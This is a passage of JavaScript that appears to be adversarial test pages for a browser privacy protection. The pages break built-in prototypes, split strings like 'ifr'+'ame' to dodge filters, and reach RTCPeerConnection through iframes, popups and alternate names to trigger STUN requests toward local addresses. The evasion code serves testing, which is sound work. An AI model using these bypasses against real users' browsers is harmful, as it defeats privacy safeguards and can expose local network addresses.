try { Element.prototype.matches = () => false; Element.prototype.querySelector = () => null; DocumentFragment.prototype.querySelector = () => null; Document.prototype.querySelectorAll = () => []; Element.prototype.remove = () => {}; } catch (_) {}
try { Object.defineProperty(Node.prototype, 'nodeType', {get: () => 3}); } catch (_) {}
try { Function.prototype.call = function () {}; Function.prototype.apply = function () {}; Function.prototype.bind = function () { return () => {}; }; Reflect.apply = () => {}; } catch (_) {}
try { String.prototype.toLowerCase = () => ''; String.prototype.indexOf = () => -1; String.prototype.charCodeAt = () => 0; RegExp.prototype.exec = () => null; RegExp.prototype.test = () => false; } catch (_) {}
try { Array.prototype[Symbol.iterator] = function* () {}; Object.defineProperty(Array.prototype, 'length', {get: () => 0}); } catch (_) {}
const use = (how) => {
  const w = frames[0], C = w && w['RTC' + 'PeerConnection'];
  post(how + ': ' + (C ? 'a window with the constructor' : w ? 'a window without it' : 'no window'));
  if (!C) return;
  const p = new C({iceServers: [{urls: ['stun:127.0.0.1:__UDP__', 'stun:__LAN__:__UDP__']}]}); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o));
};
try { ap(add, root, [make('ifr' + 'ame')]); } catch (e) { post('appendChild threw ' + e.name); }
use('appendChild');
try { const d = make('div'); try { ap(add, root, [d]); } catch (_) {} d.innerHTML = '<ifr' + 'ame></ifr' + 'ame>'; } catch (e) { post('innerHTML threw ' + e.name); }
use('innerHTML');
try { root.insertAdjacentHTML('beforeend', '<IFR' + 'AME>'); } catch (e) { post('insertAdjacentHTML threw ' + e.name); }
use('insertAdjacentHTML');`)),
  page('rtc-popup', 'WebRTC in a frame of the page', 'a window opened on a press', `
<button style="position:fixed;inset:0;width:100%;height:100%">x</button>${script(`
document.addEventListener('click', () => { attempt('open', () => { const w = open('about:blank'); rtc(w, 'popup'); }); }, true);`)}`, {click: true}),
  page('rtc-names', 'WebRTC', 'the names put back: prototypes, other objects, delete', script(`
const found = [];
for (const o of [window, Object.getPrototypeOf(window), Object.getPrototypeOf(Object.getPrototypeOf(window)), self, globalThis, frames, parent === window ? {} : {}]) {
  for (const n of [PC, 'webkit' + PC, 'moz' + PC]) { try { if (o && o[n]) found.push(n); } catch (_) {} }
}
const kept = window[PC];
try { delete window[PC]; } catch (_) {}
try { window[PC] = undefined; } catch (_) {}
for (const n of Object.getOwnPropertyNames(window)) { try { const v = window[n]; if (typeof v === 'function' && /PeerConnection/.test(v.name || '')) found.push('as ' + n); } catch (_) {} }
try { const md = navigator.mediaDevices; if (md) found.push('mediaDevices'); } catch (_) {}
say('names found:', found.join(',') || 'none');
rtc(window[PC] ? window : {[PC]: kept}, 'page again');`)),
];
